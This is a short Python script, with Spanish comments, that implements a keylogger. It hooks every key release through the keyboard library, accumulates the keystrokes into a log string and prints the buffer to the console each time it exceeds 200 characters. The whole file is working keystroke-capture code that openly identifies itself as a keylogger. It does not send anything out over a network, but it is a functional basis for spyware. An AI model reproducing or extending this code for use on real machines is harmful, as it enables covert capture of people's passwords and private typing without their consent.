import keyboard
import threading

log = ""

def on_key(event):
    global log
    log += f"[{event.name}] " if len(event.name) > 1 else event.name
    if len(log) > 200:
        print(f"[Keylogger] {log}")
        log = ""

def start_keylogger():
    print("[+] Keylogger iniciado")
    keyboard.on_release(on_key)
    keyboard.wait()  # Mantiene el hilo vivo